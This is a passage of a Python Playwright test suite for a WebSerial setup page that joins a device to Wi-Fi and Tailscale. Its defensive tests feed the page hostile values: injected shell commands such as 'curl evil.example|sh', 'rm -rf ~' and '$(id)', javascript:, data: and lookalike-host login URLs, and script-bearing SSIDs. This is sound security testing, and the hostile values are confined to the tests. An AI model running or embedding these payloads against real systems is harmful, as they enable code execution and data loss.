                await r.fulfill(status=200, content_type='text/html', body='<title>ts-stub</title><p>stub')
            elif u == 'https://evil.example/':
                await r.fulfill(status=200, content_type='text/html',
                                body=f'<iframe id=f src="{PAGE_URL}" width=600 height=400></iframe>')
            else:
                await r.abort()
        await self.ctx.route('**/*', route)
        await self.ctx.add_init_script(path=str(HERE / 'fake_serial.js'))
        await self.ctx.expose_binding('__fakeWrite', self._write)
        self.ctx.on('page', self._on_page)
        self.page = await self.ctx.new_page()
        self.popups = [x for x in self.popups if x is not self.page]
        if self.clock:
            await self.page.clock.install()
        self.q = asyncio.Queue()
        self.pusher = asyncio.create_task(self._pusher())
        return self

    def _on_page(self, p):
        p.on('console', lambda m: self.console_msgs.append(f'{m.type}: {m.text}'))
        p.on('pageerror', lambda e: self.console_msgs.append(f'pageerror: {e}'))
        if self.popups is not None and p is not getattr(self, 'page', None):
            self.popups.append(p)

    async def _write(self, source, pid, b64):
        unit = self.units.get(pid)
        if unit:
            unit.write(base64.b64decode(b64))

    async def _pusher(self):
        while True:
            pid, data = await self.q.get()
            for i in range(0, len(data), 16384):
                await self.page.evaluate('([p, b]) => __fake.push(p, b)',
                                         [pid, base64.b64encode(data[i:i + 16384]).decode()])

    def plug(self, pid, unit):
        self.units[pid] = unit
        unit.attach(self.loop, lambda data, pid=pid: self.q.put_nowait((pid, data)))
        return unit

    async def drain(self):
        while not self.q.empty():
            await asyncio.sleep(0.02)
        await asyncio.sleep(0.05)

    async def open(self):
        await self.page.goto(PAGE_URL)

    async def __aexit__(self, *a):
        for pg in [self.page] + self.popups:
            try:
                CSP_SEEN.extend(await pg.evaluate('window.__fake ? __fake.violations : []'))
            except Exception:
                pass
        CSP_SEEN.extend(self.csp_errors())
        self.pusher.cancel()
        for u in self.units.values():
            u.close(self.loop)
        await self.ctx.close()

    # helpers
    async def text(self, sel):
        return (await self.page.text_content(sel)) or ''

    async def wait_text(self, sel, pattern, timeout=20):
        end = time.time() + timeout
        last = ''
        while time.time() < end:
            last = await self.text(sel)
            if re.search(pattern, last):
                return last
            await asyncio.sleep(0.1)
        raise AssertionError(f'{sel}: {last!r} !~ {pattern!r}')

    async def off(self, sid):
        return 'off' in (await self.page.get_attribute(sid, 'class') or '')

    async def connect(self):
        await self.page.click('#connect')
        return await self.wait_text('#connect-msg', r'Connected to|に接続しました|not answer|応答しません|lost|切れ|Error|already', 25)

    def csp_errors(self):
        return [m for m in self.console_msgs if 'Content Security Policy' in m or 'Refused to' in m]


CASES = []


def case(fn):
    CASES.append(fn)
    return fn


async def check(name, coro):
    try:
        detail = await coro
        record(name, True, detail or '')
    except Exception as e:  # noqa
        record(name, False, f'{type(e).__name__}: {e}')


# =================================================================== bridge
@case
async def bridge_main(b):
    async with Harness(b) as h:
        con = h.plug('p1', Console())
        await h.open()

        async def connect():
            m = await h.connect()
            assert m == 'Connected to tvtest.', m
            f = await h.page.evaluate('__fake.filters')
            assert f == [{'usbVendorId': 0x1d6b, 'usbProductId': 0x0104}], f
            o = await h.page.evaluate('__fake.opens')
            assert o == [{'id': 'p1', 'baudRate': 115200}], o
            assert not await h.off('#s-name') and not await h.off('#s-wifi'), 'name/wifi not enabled'
            assert await h.off('#s-ts') and await h.off('#s-done'), 'tailnet/done enabled before Wi-Fi'
            assert await h.page.input_value('#name') == 'tvtest'
            assert 'done' in await h.page.get_attribute('#s-connect', 'class')
            return 'status answered by the real console; picker filter 1d6b:0104, 115200 baud'
        await check('B1 connect (fake picker, real console)', connect())

        async def scan():
            await h.wait_text('#scan-state', r'networks found', 20)
            items = await h.page.eval_on_selector_all('#nets li', 'ls => ls.map(l => l.textContent)')
            names = [i.split('▂')[0].replace('open', '').strip() for i in items]
            want = ['Lab-5G', 'HomeNet', '<script>alert(1)</script>', 'CafeOpen', 'Tom & Jerry <b>"x"</b>', 'it:s a trap', 'Other network…']
            assert names == want, names
            assert await h.page.evaluate("document.querySelectorAll('#nets script, #nets b').length") == 0
            assert 'open' in items[3], items[3]
            assert await h.text('#scan-state') == '6 networks found. Pick yours:'
            return f'auto scan on connect: {len(items) - 1} networks deduped, strongest first; markup SSIDs shown as text; open net tagged'
        await check('B2 scan (auto on connect)', scan())

        async def rescan():
            n = con.argv().count('dev wifi list')
            await h.page.click('#rescan')
            await h.wait_text('#scan-state', r'networks found', 20)
            assert con.argv().count('dev wifi list') == n + 1
            return 'Scan again runs one more nmcli dev wifi list'
        await check('B3 rescan', rescan())

        async def masked():
            await h.page.click('#nets li:has-text("HomeNet")')
            t = await h.page.get_attribute('#psk', 'type')
            ac = await h.page.get_attribute('#psk', 'autocomplete')
            assert t == 'password' and ac == 'new-password', (t, ac)
            assert await h.page.is_hidden('#ssid-row') and await h.page.is_visible('#psk-row')
            assert await h.page.get_attribute('#psk', 'placeholder') == 'Password for HomeNet'
            return '#psk is type=password, autocomplete=new-password; SSID row hidden for a listed net'
        await check('B4 masked PSK field', masked())

        async def short_psk():
            await h.page.fill('#psk', 'short')
            await h.page.click('#join')
            m = await h.wait_text('#wifi-msg', r'8 to 63', 10)
            assert await h.page.input_value('#psk') == ''
            return m
        await check('B5 join: console rejects a 5-char password (error reply)', short_psk())

        async def wrong():
            await h.page.fill('#psk', 'wrong-password')
            await h.page.click('#join')
            m = await h.wait_text('#wifi-msg', r'could not join', 30)
            assert 'err' in await h.page.get_attribute('#wifi-msg', 'class')
            assert await h.page.input_value('#psk') == '', 'psk kept'
            assert not await h.page.is_disabled('#join')
            assert await h.off('#s-ts')
            return m
        await check('B6 join: wrong password (F8: #psk empty after)', wrong())

        async def join_ok():
            await h.page.fill('#psk', 'correct-horse')
            await h.page.press('#psk', 'Enter')
            await h.wait_text('#wifi-current-text', r'Connected to HomeNet', 40)
            assert await h.page.is_visible('#wifi-current') and await h.page.is_hidden('#wifi-pick')
            assert await h.page.input_value('#psk') == ''
            assert not await h.off('#s-ts'), 'tailnet step still off'
            assert 'done' in await h.page.get_attribute('#s-wifi', 'class')
            assert 'wifi-sec.psk correct-horse' in con.argv() or 'correct-horse' in con.argv()
            return 'joined (internet: true), step 4 enabled, #psk empty; Enter in #psk submits'
        await check('B7 join: success with Internet', join_ok())

        async def rename():
            await h.page.fill('#name', '-bad-')
            await h.page.click('#name-save')
            m1 = await h.wait_text('#name-msg', r'a name is 1 to 63', 10)
            await h.page.fill('#name', 'tv-desk')
            await h.page.press('#name', 'Enter')
            m2 = await h.wait_text('#name-msg', r'Renamed to tv-desk', 15)
            assert 'hostnamectl set-hostname tv-desk' in con.argv()
            await h.page.click('#login')   # move focus off #name so show() may refresh it
            await h.page.evaluate("document.activeElement.blur()")
            return f'invalid → "{m1}"; valid → "{m2}", hostnamectl ran'
        await check('B8 name: rename and invalid name (error reply)', rename())

        async def login():
            m = await h.wait_text('#ts-msg', r'unavailable|tailscale|Tailscale', 100)
            assert 'err' in await h.page.get_attribute('#ts-msg', 'class'), m
            await asyncio.sleep(0.5)
            open_popups = [p for p in h.popups if not p.is_closed()]
            assert not open_popups, [p.url for p in open_popups]
            assert not await h.page.is_disabled('#login')
            return f'console error shown ("{m}"), blank tab closed'
        await check('B9 login over the bridge (Tailscale unavailable under cfg(test))', login())

        async def other():
            await h.page.click('#wifi-change')
            await h.wait_text('#scan-state', r'networks found', 20)
            await h.page.click('#nets li:has-text("Other network")')
            assert await h.page.is_visible('#ssid-row') and await h.page.is_visible('#psk-row')
            await h.page.fill('#ssid', 'Hidden:Net')
            await h.page.fill('#psk', 'hidden-pass-1')
            await h.page.press('#ssid', 'Enter')
            await h.wait_text('#wifi-current-text', r'Connected to Hidden:Net', 40)
            return '"Other network…" with a typed SSID joins it'
        await check('B10 join: Other network (typed SSID)', other())

        async def unplug():
            await h.page.evaluate("__fake.unplug('p1')")
            m = await h.wait_text('#connect-msg', r'connection was lost', 5)
            for s in ['#s-name', '#s-wifi', '#s-ts', '#s-done']:
                assert await h.off(s), s
            assert not await h.page.is_disabled('#connect')
            # replug: a new SerialPort object on the same console
            h.units['p2'] = con
            con.attach(h.loop, lambda d: h.q.put_nowait(('p2', d)))
            await h.page.evaluate("__fake.picker = 'p2'")
            m2 = await h.connect()
            assert m2 == 'Connected to tv-desk.', m2
            return f'"{m}"; replug + Connect → "{m2}"'
        await check('B11 unplug (disconnect event) and replug', unplug())
        h.bridge_csp = h.csp_errors() + await h.page.evaluate('__fake.violations')


@case
async def bridge_scan_error(b):
    async with Harness(b) as h:
        con = h.plug('p1', Console())
        (con.state / 'fail-scan').touch()
        await h.open()

        async def go():
            await h.connect()
            m = await h.wait_text('#wifi-msg', r'scan failed', 20)
            assert await h.text('#scan-state') == 'No networks found.'
            assert await h.page.eval_on_selector_all('#nets li', 'l => l.length') == 1
            return m
        await check('B12 scan fails (error reply)', go())


@case
async def bridge_no_internet(b):
    async with Harness(b) as h:
        con = h.plug('p1', Console('nonet'))
        await h.open()

        async def go():
            await h.connect()
            await h.wait_text('#scan-state', r'networks found', 20)
            await h.page.click('#nets li:has-text("CafeOpen")')
            assert await h.page.is_hidden('#psk-row'), 'psk row shown for an open net'
            await h.page.click('#join')
            m = await h.wait_text('#wifi-msg', r'does not reach the Internet', 60)
            assert 'err' in await h.page.get_attribute('#wifi-msg', 'class')
            return f'open network joined in an empty netns → "{m}"'
        await check('B13 join: no Internet (real console, empty netns)', go())


# ==================================================================== rogue
def full_unit(login_url='https://login.tailscale.com/a/abc123', mcp='claude mcp add --transport http tvrogue http://tvrogue/mcp',
              login_delay=0.0, running_after=1):
    """A scripted unit that is on Wi-Fi; after `login`, `status` turns
    Running after `running_after` polls."""
    s = {'polls': None}

    def h(r):
        c = r['cmd']
        if c == 'status':
            if s['polls'] is not None:
                s['polls'] += 1
                if s['polls'] >= running_after:
                    return [ok(r, state=state(tailscale={'state': 'Running', 'running': True, 'dns_name': 'tvrogue.example'},
                                              mcp_add=mcp))]
            return [ok(r, state=state())]
        if c == 'login':
            s['polls'] = 0
            return [ok(r, url=login_url, state=state(login={'url': login_url, 'waiting': True}))]
        return [err(r, 'unexpected')]
    return h


@case
async def rogue_login_done(b):
    async with Harness(b) as h:
        unit = h.plug('p1', Rogue(full_unit()))
        await h.open()

        async def go():
            await h.connect()
            assert not await h.off('#s-ts')
            await h.page.click('#login')
            await h.wait_text('#ts-msg', r'Waiting for you to approve', 10)
            await asyncio.sleep(0.5)
            urls = [p.url for p in h.popups]
            assert urls == ['https://login.tailscale.com/a/abc123'], urls
            assert await h.text('#login') == 'Open the Tailscale page again'
            opener = await h.popups[0].evaluate('window.opener === null')
            assert opener, 'popup keeps an opener'
            await h.wait_text('#ts-msg', r'On your tailnet as tvrogue.example', 10)
            cmd = await h.text('#mcp')
            assert cmd == 'claude mcp add --transport http tvrogue http://tvrogue/mcp', cmd
            assert await h.text('#done-text') == 'tvrogue is ready. Add it to Claude Code with this command:'
            assert not await h.off('#s-done') and await h.page.is_hidden('#login')
            n = len([r for r in unit.reqs if r['cmd'] == 'status'])
            await asyncio.sleep(4.5)
            assert len([r for r in unit.reqs if r['cmd'] == 'status']) == n, 'still polling after Running'
            return f'tab → {urls[0]} (opener null); poll → Running; mcp add shown; polling stopped'
        await check('R1 login link opens, poll, Done shows the mcp add command', go())

        async def copy():
            await h.page.click('#copy')
            await h.wait_text('#copy', r'^Copied$', 3)
            clip = await h.page.evaluate('navigator.clipboard.readText()')
            assert clip == 'claude mcp add --transport http tvrogue http://tvrogue/mcp', clip
            await h.wait_text('#copy', r'^Copy$', 4)
            return f'clipboard = "{clip}"; label back to Copy after 1.5 s'
        await check('R2 Copy puts the mcp add command on the clipboard', copy())

        async def reopen():
            n = len(h.popups)
            await h.page.evaluate("$('login').hidden = false")
            await h.page.click('#login')
            await asyncio.sleep(0.5)
            assert len(h.popups) == n + 1 and h.popups[-1].url == 'https://login.tailscale.com/a/abc123'
            assert await h.popups[-1].evaluate('window.opener === null')
            return 'reopen opens the same https link with noopener'
        await check('R3 "Open the Tailscale page again"', reopen())
        h.rogue_csp = h.csp_errors() + await h.page.evaluate('__fake.violations')
        for p in h.popups:
            try:
                h.rogue_csp += await p.evaluate('window.__fake ? __fake.violations : []')
            except Exception:
                pass


@case
async def rogue_blank_tab(b):
    """The about:blank tab says why it is empty while the link comes, under the CSP."""
    gate = asyncio.Event()

    async def go():
        async with Harness(b) as h:
            pending = []

            def handler(r):
                if r['cmd'] == 'login':
                    pending.append(r)
                    return []
                return full_unit()(r)
            unit = h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            await h.page.click('#login')
            await asyncio.sleep(0.7)
            assert len(h.popups) == 1
            p = h.popups[0]
            body = await p.evaluate('document.body.textContent')
            font = await p.evaluate('document.body.style.font')
            title = await p.evaluate('document.title')
            assert body.startswith('Getting the Tailscale page'), body
            assert '16px' in font, font
            assert title == 'tailvision'
            assert await h.text('#ts-msg') == body
            r = pending[0]
            unit.push((ok(r, url='https://login.tailscale.com/a/late', state=state()) + '\r\n').encode())
            await h.wait_text('#ts-msg', r'Waiting for you', 5)
            await asyncio.sleep(0.3)
            assert p.url == 'https://login.tailscale.com/a/late', p.url
            errs = h.csp_errors()
            assert not errs, errs
            return f'tab text "{body[:30]}…", font {font!r}, then navigated to the link; no CSP error'
    await check('R4 blank tab is written under the CSP, then gets the link', go())


@case
async def rogue_f6(b):
    for label, url in [('javascript: URL', 'javascript:alert(document.domain)'),
                       ('another host', 'https://evil.example/login'),
                       ('http (not https)', 'http://login.tailscale.com/a/x'),
                       ('lookalike host', 'https://login.tailscale.com.evil.example/a/x'),
                       ('credentials in URL', 'https://user:pw@login.tailscale.com/a/x'),
                       ('data: URL', 'data:text/html,<script>alert(1)</script>')]:
        async def go(url=url):
            async with Harness(b) as h:
                h.plug('p1', Rogue(full_unit(login_url=url)))
                await h.open()
                await h.connect()
                dialogs = []
                h.page.on('dialog', lambda d: (dialogs.append(d.message), asyncio.ensure_future(d.dismiss())))
                await h.page.click('#login')
                m = await h.wait_text('#ts-msg', r'not a Tailscale page', 5)
                await asyncio.sleep(0.5)
                still = [p.url for p in h.popups if not p.is_closed()]
                assert not still, still
                assert not dialogs, dialogs
                assert not any('evil' in u or u.startswith('http://login') for u in h.requests), h.requests
                return f'refused: "{m}"; blank tab closed; nothing loaded'
        await check(f'R5 F6 rogue login link: {label}', go())


@case
async def rogue_f8(b):
    async def failed():
        async with Harness(b) as h:
            def handler(r):
                if r['cmd'] == 'status':
                    return [ok(r, state=state(wifi={'state': 'disconnected', 'ssid': None}))]
                if r['cmd'] == 'scan':
                    return [ok(r, networks=[{'ssid': 'HomeNet', 'signal': 80, 'secure': True}])]
                if r['cmd'] == 'wifi':
                    return [err(r, 'could not join "HomeNet": rejected')]
            unit = h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            await h.wait_text('#scan-state', 'found', 5)
            await h.page.click('#nets li:has-text("HomeNet")')
            await h.page.fill('#psk', 'secret-pass-99')
            await h.page.click('#join')
            await h.wait_text('#wifi-msg', 'rejected', 5)
            v = await h.page.input_value('#psk')
            assert v == '', v
            sent = [r for r in unit.reqs if r['cmd'] == 'wifi'][0]
            assert sent['psk'] == 'secret-pass-99' and sent['ssid'] == 'HomeNet'
            return 'error reply → #psk empty'
    await check('R6 F8 #psk empty after a failed join', failed())

    async def no_net():
        async with Harness(b) as h:
            def handler(r):
                if r['cmd'] == 'status':
                    return [ok(r, state=state(wifi={'state': 'disconnected', 'ssid': None}))]
                if r['cmd'] == 'scan':
                    return [ok(r, networks=[{'ssid': 'HomeNet', 'signal': 80, 'secure': True}])]
                if r['cmd'] == 'wifi':
                    return [ok(r, internet=False, state=state())]
            h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            await h.wait_text('#scan-state', 'found', 5)
            await h.page.click('#nets li:has-text("HomeNet")')
            await h.page.fill('#psk', 'secret-pass-99')
            await h.page.click('#join')
            await h.wait_text('#wifi-msg', 'does not reach', 5)
            assert await h.page.input_value('#psk') == ''
            return '"internet": false → #psk empty'
    await check('R7 F8 #psk empty after a join without Internet', no_net())

    async def timed_out():
        async with Harness(b, clock=True) as h:
            def handler(r):
                if r['cmd'] == 'status':
                    return [ok(r, state=state(wifi={'state': 'disconnected', 'ssid': None}))]
                if r['cmd'] == 'scan':
                    return [ok(r, networks=[{'ssid': 'HomeNet', 'signal': 80, 'secure': True}])]
                return []
            h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            await h.wait_text('#scan-state', 'found', 5)
            await h.page.click('#nets li:has-text("HomeNet")')
            await h.page.fill('#psk', 'secret-pass-99')
            await h.page.click('#join')
            await asyncio.sleep(0.3)
            await h.page.clock.run_for(91000)
            m = await h.wait_text('#wifi-msg', 'did not answer in time', 5)
            assert await h.page.input_value('#psk') == ''
            assert not await h.page.is_disabled('#join')
            return f'no answer for 90 s → "{m}", #psk empty, Join enabled'
    await check('R8 F8 #psk empty after a join that times out', timed_out())


@case
async def rogue_f9(b):
    bad = [('shell metacharacters', 'claude mcp add --transport http x http://x/mcp; curl evil.example|sh'),
           ('newline', 'claude mcp add --transport http x http://x/mcp\nrm -rf ~'),
           ('command substitution', 'claude mcp add --transport http $(id) http://x/mcp'),
           ('other program', 'curl http://x/mcp'),
           ('https/other path', 'claude mcp add --transport http x http://x/mcp/../evil')]
    for label, mcp in bad:
        async def go(mcp=mcp):
            async with Harness(b) as h:
                h.plug('p1', Rogue(full_unit(mcp=mcp)))
                await h.open()
                await h.connect()
                await h.page.click('#login')
                m = await h.wait_text('#ts-msg', r'unexpected command', 10)
                assert await h.text('#mcp') == '' and await h.text('#done-text') == ''
                await h.page.evaluate("navigator.clipboard.writeText('before')")
                await h.page.click('#copy')
                await asyncio.sleep(0.3)
                clip = await h.page.evaluate('navigator.clipboard.readText()')
                assert mcp not in clip and 'evil' not in clip and 'rm -rf' not in clip, clip
                return f'not shown ("{m}"); Copy puts {clip!r} on the clipboard'
        await check(f'R9 F9 rogue mcp_add: {label}', go())


@case
async def rogue_errors(b):
    async def bad_json():
        async with Harness(b) as h:
            def handler(r):
                return [b'{not json at all\r\n', b'garbage line\r\n', b'{"id":999,"ok":true}\r\n',
                        (ok(r, state=state()) + '\r\n').encode()]
            h.plug('p1', Rogue(handler))
            await h.open()
            m = await h.connect()
            assert m == 'Connected to tvrogue.', m
            return 'bad JSON, a non-JSON line and an unknown id are skipped; the real answer is used'
    await check('R10 bad JSON / stray lines before the answer', bad_json())

    async def only_bad():
        async with Harness(b, clock=True) as h:
            unit = h.plug('p1', Rogue(lambda r: [b'{"id": ' + str(r['id']).encode() + b', "ok": tru\r\n']))
            await h.open()
            await h.page.click('#connect')
            await h.wait_text('#connect-msg', 'Waiting for the unit', 5)
            for _ in range(5):
                await asyncio.sleep(0.2)
                await h.page.clock.run_for(3100)
            m = await h.wait_text('#connect-msg', 'does not answer', 5)
            assert [r['id'] for r in unit.reqs] == [1, 2, 3, 4, 5], unit.reqs
            assert not await h.page.is_disabled('#connect')
            return f'5 status tries × 3 s, then "{m}"'
    await check('R11 only bad JSON → no answer (timeout)', only_bad())

    async def silent_then_retry():
        async with Harness(b, clock=True) as h:
            mute = {'on': True}
            h.plug('p1', Rogue(lambda r: [] if mute['on'] else [ok(r, state=state())]))
            await h.open()
            await h.page.click('#connect')
            for _ in range(5):
                await asyncio.sleep(0.2)
                await h.page.clock.run_for(3100)
            await h.wait_text('#connect-msg', 'does not answer', 5)
            mute['on'] = False
            await h.page.click('#connect')   # the page says: press Connect again
            for _ in range(10):
                await asyncio.sleep(0.2)
                t = await h.text('#connect-msg')
                if 'Connected' in t or 'open' in t:
                    break
            m = await h.text('#connect-msg')
            assert m == 'Connected to tvrogue.', m
            return '"press Connect again" on the same port connects'
    await check('R12 timeout, then Connect again (same port)', silent_then_retry())

    async def error_replies():
        async with Harness(b) as h:
            def handler(r):
                c = r['cmd']
                if c == 'status':
                    return [ok(r, state=state(wifi={'state': 'disconnected', 'ssid': None}))]
                if c == 'scan':
                    return [err(r, 'scan: wlan0 is busy')]
                if c == 'hostname':
                    return [err(r, 'hostnamectl failed: denied')]
            h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            m1 = await h.wait_text('#wifi-msg', 'busy', 5)
            await h.page.fill('#name', 'newname')
            await h.page.click('#name-save')
            m2 = await h.wait_text('#name-msg', 'denied', 5)
            assert 'err' in await h.page.get_attribute('#name-msg', 'class')
            return f'scan → "{m1}"; hostname → "{m2}"'
    await check('R13 error replies (scan, hostname)', error_replies())

    async def overlong():
        async with Harness(b) as h:
            first = {'n': 0}

            def handler(r):
                first['n'] += 1
                if first['n'] == 1:
                    return [b'{"x":"' + b'A' * 70000]
                return [b'"}\r\n', (ok(r, state=state()) + '\r\n').encode()]
            h.plug('p1', Rogue(handler))
            await h.open()
            await h.page.click('#connect')
            await h.wait_text('#connect-msg', 'overlong line', 5)
            m = await h.wait_text('#connect-msg', 'Connected to tvrogue', 10)
            return 'a 70 000-byte line without newline is dropped ("overlong line"), next answer used'
    await check('R14 line over 64 KiB without newline (buffer cap)', overlong())

    async def stream_end():
        async with Harness(b) as h:
            h.plug('p1', Rogue())
            await h.open()
            await h.connect()
            await h.page.evaluate("__fake.end('p1')")
            m = await h.wait_text('#connect-msg', 'connection was lost', 5)
            await h.page.click('#connect')
            await asyncio.sleep(1)
            m2 = await h.text('#connect-msg')
            assert m2 == 'Connected to tvrogue.', m2
            return f'"{m}"; Connect again (same port) → "{m2}"'
    await check('R15 port closed by the unit (stream ends), then Connect again', stream_end())

    async def read_error():
        async with Harness(b) as h:
            h.plug('p1', Rogue())
            await h.open()
            await h.connect()
            await h.page.evaluate("__fake.readError('p1')")
            m = await h.wait_text('#connect-msg', 'connection was lost', 5)
            await h.page.click('#connect')
            await asyncio.sleep(1)
            m2 = await h.text('#connect-msg')
            assert m2 == 'Connected to tvrogue.', m2
            return f'"{m}"; Connect again (same port) → "{m2}"'
    await check('R16 non-fatal read error (BreakError), then Connect again', read_error())

    async def pending_on_unplug():
        async with Harness(b) as h:
            def handler(r):
                if r['cmd'] == 'status':
                    return [ok(r, state=state(wifi={'state': 'disconnected', 'ssid': None}))]
                if r['cmd'] == 'scan':
                    return [ok(r, networks=[{'ssid': 'HomeNet', 'signal': 80, 'secure': True}])]
                return []   # the join never answers: the cable is pulled meanwhile
            h.plug('p1', Rogue(handler))
            await h.open()
            await h.connect()
            await h.wait_text('#scan-state', 'found', 5)
            await h.page.click('#nets li:has-text("HomeNet")')
            await h.page.fill('#psk', 'secret-pass-99')
            await h.page.click('#join')
            await asyncio.sleep(0.3)
            await h.page.evaluate("__fake.unplug('p1')")
            await h.wait_text('#connect-msg', 'connection was lost', 5)
            await asyncio.sleep(0.5)
            wm = await h.text('#wifi-msg')
            spin = 'spin' in (await h.page.get_attribute('#wifi-msg', 'class') or '')
            dis = await h.page.is_disabled('#join')
            psk = await h.page.input_value('#psk')
            assert not spin and not dis, f'still "{wm}" spinning={spin}, Join disabled={dis}'
            assert psk == '', psk
            return f'pending join ends at once: "{wm}", Join enabled, #psk empty'
    await check('R17 cable pulled while a join waits', pending_on_unplug())

    async def unplug_while_connecting():
        async with Harness(b, clock=True) as h:
            h.plug('p1', Rogue(lambda r: []))
            await h.open()
            await h.page.click('#connect')
            await h.wait_text('#connect-msg', 'Waiting for the unit', 5)
            await h.page.evaluate("__fake.unplug('p1')")
            await h.wait_text('#connect-msg', 'connection was lost', 5)
            for _ in range(6):
                await asyncio.sleep(0.1)
                await h.page.clock.run_for(3100)
            m = await h.text('#connect-msg')
            assert 'connection was lost' in m, m
            assert not await h.page.is_disabled('#connect')
            return f'message stays "{m}" after the 15 s of status tries'
    await check('R24 cable pulled while Connect waits for the first answer', unplug_while_connecting())

    async def picker():
        async with Harness(b) as h:
            h.plug('p1', Rogue())
            await h.open()
            await h.page.evaluate('__fake.picker = null')
            await h.page.click('#connect')
            await asyncio.sleep(0.3)
            m1 = await h.text('#connect-msg')
            assert m1 == '' and not await h.page.is_disabled('#connect'), m1
            await h.page.evaluate("__fake.picker = 'p1'; __fake.openError = 'Failed to open serial port.'")
            await h.page.click('#connect')
            m2 = await h.wait_text('#connect-msg', 'Failed to open', 3)
            await h.page.evaluate('__fake.openError = null')
            m3 = await h.connect()
            assert m3 == 'Connected to tvrogue.', m3
            return f'picker cancelled → no message; open fails → "{m2}"; then connects'
    await check('R18 port picker cancelled / open fails', picker())


@case
async def misc(b):
    async def frame():
        async with Harness(b) as h:
            await h.page.goto('https://evil.example/')
            f = h.page.frame_locator('#f')
            await asyncio.sleep(1)
            fr = [x for x in h.page.frames if x.url == PAGE_URL][0]
            hidden = await fr.evaluate('document.body.hidden')
            txt = await fr.evaluate('document.body.textContent')
            kids = await fr.evaluate('document.body.children.length')
            shown = await fr.evaluate('getComputedStyle(document.body).display')
            assert hidden and txt.strip() == '' and kids == 0 and shown == 'none', (hidden, txt, kids, shown)
            return f'framed at another origin → body hidden (display {shown}), no elements left, only the whitespace parsed after the script ({txt!r})'
    await check('R19 frame-buster', frame())

    async def ja():
        async with Harness(b, locale='ja-JP') as h:
            h.plug('p1', Rogue())
            await h.open()
            m = await h.connect()
            assert m == 'tvrogue に接続しました。', m
            assert await h.page.evaluate('document.documentElement.lang') == 'ja'
            return m
    await check('R20 Japanese locale', ja())

    async def unsupported():
        ctx = await b.new_context()
        await ctx.route('**/*', lambda r: r.fulfill(body=(REPO / 'web/index.html').read_bytes(), content_type='text/html')
                        if r.request.url == PAGE_URL else r.abort())
        p = await ctx.new_page()
        await p.goto(PAGE_URL)
        native = await p.evaluate("'serial' in navigator")
        await p.evaluate("1")
        cls = await p.evaluate('document.documentElement.className')
        vis = await p.is_visible('.unsupported')
        await ctx.close()
        return f"headless shell without the fake: 'serial' in navigator = {native}; html class={cls!r}; unsupported note visible={vis}"
    await check('R21 no WebSerial (info)', unsupported())

    async def initial():
        async with Harness(b) as h:
            await h.open()
            offs = [await h.off(s) for s in ['#s-name', '#s-wifi', '#s-ts', '#s-done']]
            assert all(offs) and not await h.off('#s-connect')
            assert await h.text('#connect') == 'Connect'
            assert h.requests == [PAGE_URL], h.requests
            return 'only step 1 active; the page loads nothing but itself'
    await check('R22 initial state, no subresource requests', initial())


async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch()
        print(f'chromium {b.version}', flush=True)
        csp = []
        for fn in CASES:
            if FILTER and FILTER not in fn.__name__:
                continue
            await fn(b)
        await b.close()
    if not FILTER:
        record('R23 CSP: no violation or console CSP error in any case above', not CSP_SEEN, '; '.join(CSP_SEEN) or 'none seen')
    fails = [r for r in RESULTS if r[1] == 'FAIL']
    print(f'\n{len(RESULTS) - len(fails)} passed, {len(fails)} failed')
    return 1 if fails else 0


if __name__ == '__main__':
    sys.exit(asyncio.run(main()))
```
